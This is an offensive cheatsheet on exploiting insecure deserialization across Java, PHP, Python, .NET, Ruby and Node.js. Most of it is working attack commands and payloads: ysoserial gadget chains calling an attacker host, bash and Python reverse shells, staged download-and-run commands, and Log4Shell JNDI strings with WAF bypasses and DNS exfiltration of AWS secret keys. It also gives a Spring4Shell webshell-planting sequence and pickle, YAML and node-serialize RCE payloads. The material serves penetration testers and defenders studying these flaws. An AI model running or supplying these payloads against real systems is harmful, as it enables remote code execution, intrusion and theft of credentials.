# Insecure Deserialization

> Insecure deserialization occurs when applications deserialize data from untrusted sources without proper validation, allowing attackers to manipulate serialized objects to achieve remote code execution (RCE), privilege escalation, injection attacks, or denial of service. It consistently ranks in the OWASP Top 10 and has been the root cause of critical vulnerabilities like Log4Shell (CVE-2021-44228), Spring4Shell (CVE-2022-22965), and Apache Commons Collections gadget chains. This cheatsheet covers exploitation techniques across Java, PHP, Python, .NET, Ruby, and Node.js.

## Summary

* [Tools](#tools)
* [Detection](#detection)
* [Java Deserialization](#java-deserialization)
    * [Identifying Serialized Java Objects](#identifying-serialized-java-objects)
    * [Commons Collections Gadgets](#commons-collections-gadgets)
    * [ysoserial Payloads](#ysoserial-payloads)
    * [RMI / JNDI / LDAP Attacks](#rmi--jndi--ldap-attacks)
    * [Log4Shell (CVE-2021-44228)](#log4shell-cve-2021-44228)
    * [Spring4Shell (CVE-2022-22965)](#spring4shell-cve-2022-22965)
    * [Java Deserialization Filters Bypass](#java-deserialization-filters-bypass)
* [PHP Deserialization](#php-deserialization)
    * [unserialize() Exploitation](#unserialize-exploitation)
    * [phar:// Deserialization](#phar-deserialization)
    * [phpggc Gadget Chains](#phpggc-gadget-chains)
* [Python Deserialization](#python-deserialization)
    * [pickle Exploitation](#pickle-exploitation)
    * [PyYAML Exploitation](#pyyaml-exploitation)
    * [shelve and marshal](#shelve-and-marshal)
* [.NET Deserialization](#net-deserialization)
    * [BinaryFormatter](#binaryformatter)
    * [ObjectStateFormatter / ViewState](#objectstateformatter--viewstate)
    * [JSON.NET TypeNameHandling](#jsonnet-typenamehandling)
    * [XmlSerializer](#xmlserializer)
    * [ysoserial.net Payloads](#ysoserialnet-payloads)
* [Ruby Deserialization](#ruby-deserialization)
    * [Marshal.load](#marshalload)
    * [YAML.load](#yamlload)
* [Node.js Deserialization](#nodejs-deserialization)
    * [node-serialize](#node-serialize)
    * [funcster](#funcster)
* [Exploitation Patterns](#exploitation-patterns)
* [MITRE ATT&CK Mapping](#mitre-attck-mapping)
* [References](#references)

## Tools

| Tool | Description |
|------|-------------|
| [ysoserial](https://github.com/frohoff/ysoserial) | Java deserialization exploit generator |
| [ysoserial-modified](https://github.com/pimps/ysoserial-modified) | Extended ysoserial with additional gadgets |
| [marshalsec](https://github.com/mbechler/marshalsec) | Java unmarshalling exploits (JNDI/RMI/LDAP) |
| [JNDI-Exploit-Kit](https://github.com/pimps/JNDI-Exploit-Kit) | JNDI exploitation tool |
| [JNDIExploit](https://github.com/feihong-cs/JNDIExploit) | JNDI injection exploit tool |
| [phpggc](https://github.com/ambionics/phpggc) | PHP gadget chain generator |
| [ysoserial.net](https://github.com/pwntester/ysoserial.net) | .NET deserialization exploit generator |
| [GadgetProbe](https://github.com/BishopFox/GadgetProbe) | Probe for Java deserialization gadgets on remote classpath |
| [SerializationDumper](https://github.com/NickstaDB/SerializationDumper) | Parse and dump Java serialization streams |
| [Freddy](https://github.com/nccgroup/freddy) | Burp extension for deserialization detection |
| [Java-Deserialization-Cheat-Sheet](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet) | Comprehensive reference |

## Detection

**Indicators of serialized data in traffic:**

| Format | Signature |
|--------|-----------|
| Java (binary) | `AC ED 00 05` (hex) or `rO0AB` (base64) |
| Java (XML - XStream) | `<java>`, `<object>`, `<void>` tags |
| PHP | `O:4:"User":2:{s:4:"name";s:5:"admin"...}` |
| .NET (BinaryFormatter) | `AAEAAAD/////` (base64) or `00 01 00 00 00 FF FF FF FF` (hex) |
| .NET (ViewState) | `__VIEWSTATE` parameter, `wEP` prefix (base64) |
| Python (pickle) | `\x80\x04\x95` (protocol 4), `cos\nsystem\n` |
| Ruby (Marshal) | `\x04\x08` magic bytes |
| YAML | `--- !ruby/object:`, `!!python/object:` |
| JSON (.NET) | `"$type":` field |

```bash
# Burp Suite - scan for deserialization
# Install Freddy extension -> passive scanning detects serialized objects

# Manual detection - look for base64 blobs in:
# - Cookies (especially ViewState, JSESSIONID-adjacent data)
# - Hidden form fields
# - API request/response bodies
# - HTTP headers (Authorization, custom headers)
# - WebSocket messages

# Check for Java serialization
echo "BASE64_DATA" | base64 -d | xxd | head -1
# If starts with ACED0005 -> Java serialized object
```

## Java Deserialization

### Identifying Serialized Java Objects

```bash
# Magic bytes in hex
echo -n "rO0AB" | base64 -d | xxd
# AC ED 00 05 = Java serialization stream

# In HTTP traffic, look for:
# - Cookie values starting with rO0AB
# - POST body with binary data starting with ACED
# - Base64 encoded data in parameters
# - Content-Type: application/x-java-serialized-object

# Parse serialized object
java -jar SerializationDumper.jar -r serialized_data.bin

# Probe for available gadget libraries on target
java -jar GadgetProbe.jar -t target_serialized_endpoint -w wordlist.txt
```

### Commons Collections Gadgets

The Apache Commons Collections library has historically been the most exploited gadget chain source. Key chains:

```bash
# CommonsCollections1 (CC 3.1)
# InvokerTransformer chain -> Runtime.exec()
# Works with: Commons Collections 3.1, JDK < 8u72

# CommonsCollections2 (CC 4.0)
# PriorityQueue + TransformingComparator -> TemplatesImpl
# Works with: Commons Collections 4.0

# CommonsCollections3 (CC 3.1)
# TrAXFilter + InstantiateTransformer -> TemplatesImpl
# Works with: Commons Collections 3.1, JDK < 8u72

# CommonsCollections5 (CC 3.1)
# BadAttributeValueExpException -> TiedMapEntry -> LazyMap
# Works with: Commons Collections 3.1, JDK >= 8

# CommonsCollections6 (CC 3.1)
# HashSet -> HashMap -> TiedMapEntry -> LazyMap
# Works with: Commons Collections 3.1, all JDK versions

# CommonsCollections7 (CC 3.1)
# Hashtable collision -> LazyMap chain
# Works with: Commons Collections 3.1, all JDK versions
```

### ysoserial Payloads

```bash
# Generate payload with ysoserial
java -jar ysoserial.jar CommonsCollections6 "curl http://ATTACKER_IP/rce" > payload.bin

# Base64 encode for HTTP transmission
java -jar ysoserial.jar CommonsCollections6 "curl http://ATTACKER_IP/rce" | base64 -w0

# Common gadget chains and their library requirements
# CommonsCollections1-7  -> Apache Commons Collections 3.x/4.x
# CommonsBeanutils1      -> Apache Commons Beanutils
# Spring1/Spring2        -> Spring Framework
# Groovy1                -> Apache Groovy
# Hibernate1/Hibernate2  -> Hibernate ORM
# JBossInterceptors1     -> JBoss Interceptors
# Jdk7u21               -> JDK 7u21 (no additional libs)
# URLDNS                -> No dependencies (DNS only, good for detection)
# BeanShell1            -> BeanShell
# Clojure              -> Clojure
# Click1               -> Apache Click
# Vaadin1              -> Vaadin framework

# DNS-based detection (doesn't execute commands, just confirms deserialization)
java -jar ysoserial.jar URLDNS "http://UNIQUE_ID.burpcollaborator.net" | base64 -w0

# Reverse shell payloads
# bash reverse shell (base64 encoded to avoid bad characters)
PAYLOAD=$(echo -n "bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1" | base64)
java -jar ysoserial.jar CommonsCollections6 "bash -c {echo,$PAYLOAD}|{base64,-d}|{bash,-i}" > payload.bin

# Multiple execution commands
java -jar ysoserial.jar CommonsCollections6 "wget http://ATTACKER_IP/shell.sh -O /tmp/shell.sh" > stage1.bin
java -jar ysoserial.jar CommonsCollections6 "chmod +x /tmp/shell.sh" > stage2.bin
java -jar ysoserial.jar CommonsCollections6 "/tmp/shell.sh" > stage3.bin
```

### RMI / JNDI / LDAP Attacks

```bash
# Start malicious LDAP/RMI server with marshalsec
java -cp marshalsec.jar marshalsec.jndi.LDAPRefServer "http://ATTACKER_IP:8888/#Exploit" 1389
java -cp marshalsec.jar marshalsec.jndi.RMIRefServer "http://ATTACKER_IP:8888/#Exploit" 1099

# JNDI-Exploit-Kit (all-in-one)
java -jar JNDI-Exploit-Kit.jar -L ATTACKER_IP:1389 -C "id"

# Exploit class (Exploit.java -> compile -> host on HTTP server)
# public class Exploit {
#     static {
#         try { Runtime.getRuntime().exec("curl http://ATTACKER/pwned"); }
#         catch (Exception e) {}
#     }
# }
javac Exploit.java
python3 -m http.server 8888

# JNDI lookup strings
# ldap://ATTACKER:1389/Exploit
# rmi://ATTACKER:1099/Exploit
# dns://ATTACKER/test

# Serialized JNDI reference in Java object
# If the target performs a JNDI lookup with attacker-controlled input
# InitialContext.lookup("ldap://ATTACKER:1389/Exploit")
```

### Log4Shell (CVE-2021-44228)

```bash
# Basic Log4Shell payload
${jndi:ldap://ATTACKER:1389/Exploit}

# Payload locations (any logged user input)
# - User-Agent header
# - X-Forwarded-For header
# - Referer header
# - Username field
# - Search queries
# - API request bodies
# - Any field that gets logged

# Detection payloads (DNS callback)
${jndi:ldap://UNIQUE.burpcollaborator.net/test}
${jndi:dns://UNIQUE.burpcollaborator.net/test}

# WAF bypass variants
${${lower:j}ndi:${lower:l}dap://ATTACKER:1389/Exploit}
${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://ATTACKER:1389/Exploit}
${${env:NaN:-j}ndi${env:NaN:-:}${env:NaN:-l}dap${env:NaN:-:}//ATTACKER:1389/Exploit}
${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://ATTACKER:1389/Exploit}
${${upper:j}${upper:n}${upper:d}${upper:i}:${upper:l}${upper:d}${upper:a}${upper:p}://ATTACKER:1389/Exploit}

# Data exfiltration via DNS
${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.ATTACKER.com/test}
${jndi:ldap://${sys:java.version}.ATTACKER.com/test}
${jndi:ldap://${hostName}.ATTACKER.com/test}

# Log4j information disclosure (without RCE)
${java:version}
${java:os}
${env:PATH}
${env:HOSTNAME}
${sys:user.dir}

# Affected versions: Log4j 2.0-beta9 through 2.14.1
# Patches: 2.15.0 (incomplete), 2.16.0 (disables JNDI), 2.17.0+ (fully fixed)
# CVE-2021-45046 bypasses 2.15.0 fix
# CVE-2021-45105 DoS in 2.16.0
```

### Spring4Shell (CVE-2022-22965)

```bash
# Affects: Spring Framework 5.3.0 to 5.3.17, 5.2.0 to 5.2.19
# Requires: JDK 9+, deployed as WAR on Tomcat
# Mechanism: class.module.classLoader property manipulation

# Exploit: modify Tomcat logging to write a webshell
# Step 1: Set Tomcat access log pattern to JSP code
curl -X POST "https://target.com/vulnerable_endpoint" \
  --data "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20%25%7Bc1%7Di.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%7D%20%25%7Bsuffix%7Di"

# Step 2: Set log file name to .jsp
curl -X POST "https://target.com/vulnerable_endpoint" \
  --data "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp"

# Step 3: Set log directory to webapps
curl -X POST "https://target.com/vulnerable_endpoint" \
  --data "class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT"

# Step 4: Set log filename prefix
curl -X POST "https://target.com/vulnerable_endpoint" \
  --data "class.module.classLoader.resources.context.parent.pipeline.first.prefix=shell"

# Step 5: Set headers and trigger logging
curl -H "c1: Runtime" -H "c2: <%" -H "suffix: %>//" "https://target.com/vulnerable_endpoint"

# Step 6: Access webshell
curl "https://target.com/shell.jsp?pwd=j&cmd=id"
```

### Java Deserialization Filters Bypass

```bash
# JEP 290 (JDK 9+) introduced serialization filters
# ObjectInputFilter can blacklist classes

# Bypass techniques:
# 1. Find gadgets not in the blacklist
# 2. Use nested/wrapped serialization (serialize inside serialize)
# 3. Use alternative serialization formats (JSON, XML, YAML)
# 4. Use JRMP (Java Remote Method Protocol) deserialization
java -jar ysoserial.jar JRMPClient "ATTACKER:1099" > payload.bin
# On attacker: ysoserial listener
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections6 "id"
```

## PHP Deserialization

### unserialize() Exploitation

```php
// Vulnerable code pattern
$obj = unserialize($_GET['data']);
// or: unserialize($_COOKIE['session']);

// Magic methods triggered during deserialization:
// __wakeup()     - called on unserialize()
// __destruct()   - called when object is destroyed
// __toString()   - called when object is used as string
// __call()       - called on undefined method
// __get()/__set() - called on undefined property access
```

```bash
# Basic PHP serialized object
# O:4:"User":2:{s:4:"name";s:5:"admin";s:4:"role";s:5:"admin";}

# Type juggling via deserialization
# a:2:{s:8:"username";s:5:"admin";s:8:"password";b:1;}
# b:1 = boolean true, may bypass loose comparison (== instead of ===)

# Manipulate object properties
# Original: O:4:"User":1:{s:4:"role";s:4:"user";}
# Modified: O:4:"User":1:{s:4:"role";s:5:"admin";}

# POP chain exploitation (Property Oriented Programming)
# Chain magic methods across multiple classes to achieve RCE
# Example: __destruct() -> __toString() -> __call() -> exec()

# __wakeup() bypass (CVE-2016-7124, PHP < 5.6.25 / 7.0.10)
# Increase property count beyond actual properties
# O:4:"User":3:{s:4:"name";s:5:"admin";}
# 3 declared but only 1 property -> __wakeup() skipped
```

### phar:// Deserialization

The `phar://` stream wrapper triggers deserialization of the manifest metadata when a phar file is accessed, even without calling `unserialize()`.

```bash
# Functions that trigger phar:// deserialization:
# file_exists(), file_get_contents(), fopen(), file(), is_dir(), is_file()
# copy(), rename(), unlink(), stat(), fileatime(), filegroup()
# include(), require() (and _once variants)
# getimagesize(), exif_read_data()
# Any function that accepts a file path with stream wrapper

# Create malicious phar
# phar_creator.php:
# <?php
# $phar = new Phar('malicious.phar');
# $phar->startBuffering();
# $phar->addFromString('test.txt', 'test');
# $phar->setStub('<?php __HALT_COMPILER(); ?>');
# $obj = new VulnerableClass();
# $obj->command = 'id';
# $phar->setMetadata($obj);
# $phar->stopBuffering();
# ?>

# Trigger via file operation
# If the app does: file_exists($_GET['file'])
# Request: ?file=phar://uploads/malicious.jpg/test.txt

# phar:// bypass (if phar:// is filtered)
# compress.zlib://phar://...
# compress.bzip2://phar://...
# php://filter/resource=phar://...
```

### phpggc Gadget Chains

```bash
# List available gadget chains
phpggc -l

# Generate payload
phpggc Laravel/RCE1 system id
phpggc Symfony/RCE4 "system" "id"
phpggc Monolog/RCE1 system id

# Generate as phar file
phpggc -p phar -o malicious.phar Monolog/RCE1 system id

# Generate as phar with JPEG polyglot
phpggc -p phar -pp malicious.jpg Monolog/RCE1 system id

# Common framework chains:
# Laravel/RCE1-9       -> Laravel framework
# Symfony/RCE1-5       -> Symfony framework
# Monolog/RCE1-3       -> Monolog logging library
# Guzzle/RCE1          -> Guzzle HTTP client
# Doctrine/RCE1-2      -> Doctrine ORM
# WordPress/RCE1-2     -> WordPress CMS
# Yii/RCE1             -> Yii framework
# ThinkPHP/RCE1-2      -> ThinkPHP framework
# Magento/SQLI1        -> Magento (SQL injection)

# Fast destruct technique (force immediate __destruct call)
phpggc -f Laravel/RCE1 system id
```

## Python Deserialization

### pickle Exploitation

```python
# pickle.loads() / pickle.load() execute arbitrary code
# Any class with __reduce__ method can execute code during unpickling

# Malicious pickle payload generator
import pickle
import os
import base64

class RCE:
    def __reduce__(self):
        return (os.system, ('curl http://ATTACKER/rce',))

payload = base64.b64encode(pickle.dumps(RCE())).decode()
print(payload)

# More sophisticated payload (reverse shell)
import pickle
import base64

class RevShell:
    def __reduce__(self):
        import os
        return (os.system, ('python3 -c \'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/bash","-i"])\'',))

print(base64.b64encode(pickle.dumps(RevShell())).decode())
```

```bash
# Common Python frameworks that use pickle:
# - Flask sessions (if SECRET_KEY is known, session cookies are signed pickles)
# - Django (PickleSerializer, rarely used)
# - Celery task queues (default serializer was pickle before 4.0)
# - Redis/Memcached cache backends

# Flask session cookie forgery with known SECRET_KEY
# Install flask-unsign
pip install flask-unsign
flask-unsign --decode --cookie "COOKIE_VALUE"
flask-unsign --sign --cookie "{'admin': True}" --secret "SECRET_KEY"

# If pickle-based session:
flask-unsign --sign --cookie "PICKLE_B64" --secret "SECRET_KEY" --legacy
```

### PyYAML Exploitation

```python
# yaml.load() without Loader= (or with yaml.FullLoader in older versions)
# can instantiate arbitrary Python objects

# RCE via YAML deserialization
# payload.yaml:
# !!python/object/apply:os.system ['curl http://ATTACKER/rce']

# Alternative payloads
# !!python/object/apply:subprocess.check_output [['id']]
# !!python/object/apply:os.popen ['id']
# !!python/object/new:subprocess.Popen [['bash','-c','curl ATTACKER']]
```

```bash
# Detect unsafe YAML loading
grep -r "yaml.load\|yaml.unsafe_load\|yaml.full_load" --include="*.py" .

# Safe: yaml.safe_load() - only allows basic types
# Unsafe: yaml.load() without Loader, yaml.unsafe_load(), yaml.full_load() (< 5.1)
```

### shelve and marshal

```python
# shelve uses pickle internally
import shelve
db = shelve.open('data')  # attacker-controlled file -> RCE via pickle

# marshal module (Python bytecode serialization)
# Less commonly exploited but can execute code if bytecode is controlled
import marshal
code = marshal.loads(malicious_data)  # can load arbitrary bytecode
exec(code)

# jsonpickle (third-party library)
# If untrusted input is passed to jsonpickle.decode()
import jsonpickle
obj = jsonpickle.decode('{"py/reduce": [{"py/type": "os.system"}, {"py/tuple": ["id"]}]}')
```

## .NET Deserialization

### BinaryFormatter

```bash
# BinaryFormatter.Deserialize() is inherently insecure
# Microsoft recommends never using it with untrusted data

# Magic bytes: 00 01 00 00 00 FF FF FF FF
# Base64: AAEAAAD/////

# Generate payloads with ysoserial.net
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "calc.exe" -o base64

# Common gadget chains:
# TypeConfuseDelegate  -> System.dll
# PSObject            -> System.Management.Automation.dll
# TextFormattingRunProperties -> PresentationFramework.dll
# WindowsIdentity     -> mscorlib.dll
# ClaimsPrincipal     -> mscorlib.dll
```

### ObjectStateFormatter / ViewState

```bash
# ViewState is a .NET mechanism for maintaining page state
# If ViewState MAC validation is disabled or key is known -> RCE

# Check if ViewState MAC is enabled
# Look for: __VIEWSTATEGENERATOR, __VIEWSTATE in page source
# enableViewStateMac="false" in web.config = vulnerable

# If MAC key is known (from web.config disclosure, etc.)
ysoserial.exe -p ViewState -g TypeConfuseDelegate -c "calc.exe" \
  --validationalg="SHA1" --validationkey="KEY" \
  --generator="GENERATOR" --viewstateuserkey="" \
  --islegacy --isdebug

# ViewState without MAC (very old .NET or misconfigured)
ysoserial.exe -g TypeConfuseDelegate -f ObjectStateFormatter -c "calc.exe" -o base64
# Insert into __VIEWSTATE parameter

# Blacklist3r - check if ViewState is decryptable
Blacklist3r.exe --viewstate VIEWSTATE_VALUE --generator GENERATOR_VALUE
```

### JSON.NET TypeNameHandling

```bash
# If TypeNameHandling is not None, JSON.NET deserializes type information
# Settings: None (safe), Objects, Arrays, All, Auto

# Detection: look for "$type" in JSON responses or requests
{"$type":"System.Data.DataSet, System.Data","Tables":[...]}

# RCE payload via ObjectDataProvider
{
    "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
    "MethodName": "Start",
    "MethodParameters": {
        "$type": "System.Collections.ArrayList",
        "$values": ["cmd","/c calc.exe"]
    },
    "ObjectInstance": {
        "$type": "System.Diagnostics.Process, System"
    }
}

# Generate with ysoserial.net
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"

# ActivitySurrogateSelector gadget (bypasses some filters)
ysoserial.exe -g ActivitySurrogateSelector -f Json.Net -c "calc.exe"
```

### XmlSerializer

```bash
# XmlSerializer with attacker-controlled Type is dangerous
# If the type parameter comes from user input:
# new XmlSerializer(Type.GetType(userInput))

# Generate payload
ysoserial.exe -g ObjectDataProvider -f XmlSerializer -c "calc.exe"

# XmlSerializer is generally safe if the type is hardcoded
# Only dangerous when type is derived from untrusted input
```

### ysoserial.net Payloads

```bash
# List all gadgets
ysoserial.exe -l

# Generate for specific formatter
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "whoami" -o base64
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "calc.exe"
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "calc.exe" -o base64
ysoserial.exe -g WindowsIdentity -f BinaryFormatter -c "calc.exe" -o base64

# Plugins
ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd /c whoami > C:\\temp\\out.txt" --apppath="/app" --islegacy --validationalg="SHA1" --validationkey="KEY"
ysoserial.exe -p DotNetNuke -m read_file -f "C:\\web.config"

# Common .NET formatters:
# BinaryFormatter      -> Binary serialization
# SoapFormatter        -> SOAP XML serialization
# NetDataContractSerializer -> WCF DataContract
# LosFormatter         -> ASP.NET Limited Object Serialization
# ObjectStateFormatter -> ASP.NET ViewState
# Json.Net            -> Newtonsoft JSON
# XmlSerializer       -> XML serialization
# DataContractSerializer -> WCF contracts
# JavaScriptSerializer -> Microsoft JSON
```

## Ruby Deserialization

### Marshal.load

```ruby
# Marshal.load with untrusted data = RCE
# Ruby's native object serialization

# Universal deserialisation gadget for Ruby 2.x (by Luke Jahnke, elttam)
# Uses Gem::Installer or Gem::Requirement chains
```

```bash
# Generate payload with Rubyland (custom tool)
# or manually craft:

ruby -e '
require "erb"
deser = ERB.allocate
deser.instance_variable_set(:@src, "system(\"id\")")
deser.instance_variable_set(:@filename, "1")
deser.instance_variable_set(:@lineno, 1)

proxy = Gem::StubSpecification.allocate
proxy.instance_variable_set(:@loaded_from, "|id")

puts Marshal.dump([deser, proxy]).unpack("H*")[0]
'

# Detection
grep -r "Marshal.load\|Marshal.restore" --include="*.rb" .

# Common vectors:
# - Rails session cookies (if secret_key_base is known)
# - Redis/Memcached cache (if data is not integrity-checked)
# - Custom protocols using Marshal
```

### YAML.load

```bash
# Ruby YAML.load (Psych) can instantiate arbitrary Ruby objects
# YAML.safe_load is the safe alternative

# RCE payload (Ruby < 2.7.2)
---
!ruby/object:Gem::Installer
i: x
!ruby/object:Gem::SpecFetcher
i: y
!ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
       read: 0
       header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
       socket: &1 !ruby/object:Gem::RequestSet
           sets: !ruby/object:Net::WriteAdapter
               socket: !ruby/module 'Kernel'
               method_id: :system
           git_set: id
       method_id: :resolve

# Detection
grep -r "YAML.load\b" --include="*.rb" .
# Safe: YAML.safe_load, YAML.load with permitted_classes
```

## Node.js Deserialization

### node-serialize

```bash
# node-serialize library allows code execution via IIFE in serialized objects
# If the app uses: var obj = serialize.unserialize(userInput);

# RCE payload (Immediately Invoked Function Expression)
{"rce":"_$$ND_FUNC$$_function(){require('child_process').execSync('id')}()"}

# Reverse shell payload
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('bash -c \"bash -i >& /dev/tcp/ATTACKER/4444 0>&1\"')}()"}

# Base64 encoded for transport
echo -n '{"rce":"_$$ND_FUNC$$_function(){require(\"child_process\").execSync(\"id\")}()"}' | base64

# Detection
grep -r "require.*serialize\|\.unserialize\|\.deserialize" --include="*.js" .
grep -r "node-serialize\|serialize-javascript\|funcster" package.json
```

### funcster

```bash
# funcster module serializes/deserializes functions
# If untrusted input reaches funcster.deepDeserialize():

# Payload
{"foo":{"__js_function":"function(){require('child_process').execSync('id')}"}}

# Detection
grep -r "funcster" package.json
grep -r "deepDeserialize\|deepSerialize" --include="*.js" .
```

## Exploitation Patterns

```
1. IDENTIFY serialized data in traffic (magic bytes, base64 patterns, $type fields)
2. DETERMINE the technology stack (Java/PHP/.NET/Python/Ruby/Node)
3. ENUMERATE available gadget libraries (GadgetProbe for Java, manual for others)
4. GENERATE payload with appropriate tool (ysoserial, phpggc, ysoserial.net)
5. DELIVER payload via the identified injection point
6. VERIFY execution (DNS callback first, then command execution)

Common injection points:
- Cookies (session data, ViewState, remember-me tokens)
- HTTP parameters (POST body, query string)
- HTTP headers (Authorization, custom headers)
- File uploads (phar://, polyglot files)
- Database records (cached objects, queue messages)
- Message queues (RabbitMQ, Kafka, ActiveMQ, Redis)
- WebSocket messages
- API request/response bodies (JSON with $type, XML with class info)

Defense bypass:
- Use DNS-only payload first (URLDNS, Collaborator)
- Try multiple gadget chains (different library versions)
- Encode payloads (base64, URL encoding, Unicode)
- Use JRMP two-stage attack to bypass filters
- For phar://, use polyglot files (JPEG+phar, GIF+phar)
- Chain with other vulns (SSRF -> deserialization, file upload -> phar)
```

## MITRE ATT&CK Mapping

| Technique | ID | Tactic |
|-----------|-----|--------|
| Exploit Public-Facing Application | T1190 | Initial Access |
| Exploitation for Client Execution | T1203 | Execution |
| Exploitation for Privilege Escalation | T1068 | Privilege Escalation |

## References

* [PayloadsAllTheThings - Insecure Deserialization](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization)
* [PortSwigger - Insecure Deserialization](https://portswigger.net/web-security/deserialization)
* [OWASP - Deserialization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
* [GrrrDog - Java Deserialization Cheat Sheet](https://github.com/GrrrDog/Java-Deserialization-Cheat-Sheet)
* [HackTricks - Deserialization](https://book.hacktricks.wiki/en/pentesting-web/deserialization/index.html)
* [ysoserial Documentation](https://github.com/frohoff/ysoserial)
* [phpggc Documentation](https://github.com/ambionics/phpggc)
* [ysoserial.net Documentation](https://github.com/pwntester/ysoserial.net)
* [Alvaro Muñoz & Oleksandr Mirosh - Friday the 13th: JSON Attacks (BlackHat 2017)](https://www.blackhat.com/docs/us-17/thursday/us-17-Munoz-Friday-The-13th-JSON-Attacks-wp.pdf)
* [Chris Frohoff - Marshalling Pickles (AppSecCali 2015)](https://frohoff.github.io/appseccali-marshalling-pickles/)
